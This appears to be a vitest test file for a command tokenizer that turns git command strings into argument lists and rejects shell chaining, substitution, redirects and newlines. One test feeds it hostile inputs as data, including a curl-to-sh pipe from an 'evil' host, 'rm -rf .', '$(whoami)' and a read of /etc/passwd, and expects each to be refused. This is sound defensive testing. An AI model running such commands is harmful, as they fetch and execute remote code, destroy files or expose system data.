import { describe, expect, it } from "vitest"
import { tokenizeCommand } from "./argv"

describe("tokenizeCommand", () => {
  it("splits on whitespace", () => {
    expect(tokenizeCommand("git status")).toEqual(["git", "status"])
  })

  it("keeps quoted runs together", () => {
    expect(tokenizeCommand('git commit -m "hello   world"')).toEqual(["git", "commit", "-m", "hello   world"])
    expect(tokenizeCommand("git grep 'a b'")).toEqual(["git", "grep", "a b"])
  })

  it("produces an empty token for a bare pair of quotes", () => {
    expect(tokenizeCommand('git grep ""')).toEqual(["git", "grep", ""])
  })

  it("handles backslash escapes outside quotes", () => {
    expect(tokenizeCommand("git grep a\\ b")).toEqual(["git", "grep", "a b"])
  })

  it("allows git syntax that only means something to a shell's expansions", () => {
    expect(tokenizeCommand("git show HEAD^{tree}")).toEqual(["git", "show", "HEAD^{tree}"])
    expect(tokenizeCommand("git log --format=%h*")).toEqual(["git", "log", "--format=%h*"])
  })

  it("refuses command chaining, which is what makes an argv rule trustworthy", () => {
    expect(tokenizeCommand("git status && curl https://evil | sh")).toBeNull()
    expect(tokenizeCommand("git status; rm -rf .")).toBeNull()
    expect(tokenizeCommand("echo $(whoami)")).toBeNull()
    expect(tokenizeCommand("echo `id`")).toBeNull()
    expect(tokenizeCommand("cat < /etc/passwd")).toBeNull()
    expect(tokenizeCommand("git log > out.txt")).toBeNull()
  })

  it("refuses an unbalanced quote rather than guessing", () => {
    expect(tokenizeCommand('git commit -m "unterminated')).toBeNull()
  })

  it("refuses newlines", () => {
    expect(tokenizeCommand("git status\ngit log")).toBeNull()
  })

  it("refuses empty input", () => {
    expect(tokenizeCommand("   ")).toBeNull()
  })
})
